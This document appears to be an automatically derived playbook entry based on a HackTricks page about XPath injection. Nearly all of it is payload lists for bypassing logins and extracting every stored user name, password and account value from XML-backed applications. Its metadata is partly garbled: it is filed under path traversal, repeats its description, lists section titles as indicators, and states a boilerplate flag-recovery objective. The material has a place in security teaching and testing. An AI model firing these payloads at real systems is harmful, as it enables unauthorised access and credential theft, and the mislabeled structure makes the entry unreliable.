# XPATH injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CBDDB695B607BFB0`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/xpath-injection.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/xpath-injection.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

An attack technique known as XPath Injection is utilized to take advantage of applications that form XPath (XML Path Language) queries based on user input to query or navigate XML documents.

## Concept

An attack technique known as XPath Injection is utilized to take advantage of applications that form XPath (XML Path Language) queries based on user input to query or navigate XML documents.

## Objective

Reproduce the documented solution for XPATH injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Double OR in Username or in password** (is valid with only 1 vulnerable field)
- String extraction
- String extraction (command 2)

## Tools

python, strings, file

## Phases

### analysis: **Double OR in Username or in password** (is valid with only 1 vulnerable field)

IMPORTANT: Notice that the "and" is the first operation made.

Documented artifact:
Bypass with first match
(This requests are also valid without spaces)
' or /* or '
' or "a" or '
' or 1 or '
' or true() or '
string(//user[name/text()='' or true() or '' and password/text()='']/account/text())

Select account
'or string-length(name(.))<10 or' #Select account with length(name)<10
'or contains(name,'adm') or' #Select first account having "adm" in the name
'or contains(.,'adm') or' #Select first account having "adm" in the current value
'or position()=2 or' #Select 2º account
string(//user[name/text()=''or position()=2 or'' and password/text()='']/account/text())

Select account (name known)
admin' or '
admin' or '1'='2
string(//user[name/text()='admin' or '1'='2' and password/text()='']/account/text())

### exfiltration: String extraction

The output contains strings and the user can manipulate the values to search:

```bash
/user/username[contains(., '+VALUE+')]
```

### exfiltration: String extraction (command 2)

The output contains strings and the user can manipulate the values to search:

Documented artifact:
') or 1=1 or (' #Get all names
') or 1=1] | //user/password[('')=(' #Get all names and passwords
') or 2=1] | //user/node()[('')=(' #Get all values
')] | //./node()[('')=(' #Get all values
')] | //node()[('')=(' #Get all values
') or 1=1] | //user/password[('')=(' #Get all names and passwords
')] | //password%00 #All names and passwords (abusing null injection)
')]/../*[3][text()!=(' #All the passwords
')] | //user/*[1] | a[(' #The ID of all users
')] | //user/*[2] | a[(' #The name of all users
')] | //user/*[3] | a[(' #The password of all users
')] | //user/*[4] | a[(' #The account of all users

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/xpath-injection.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/xpath-injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
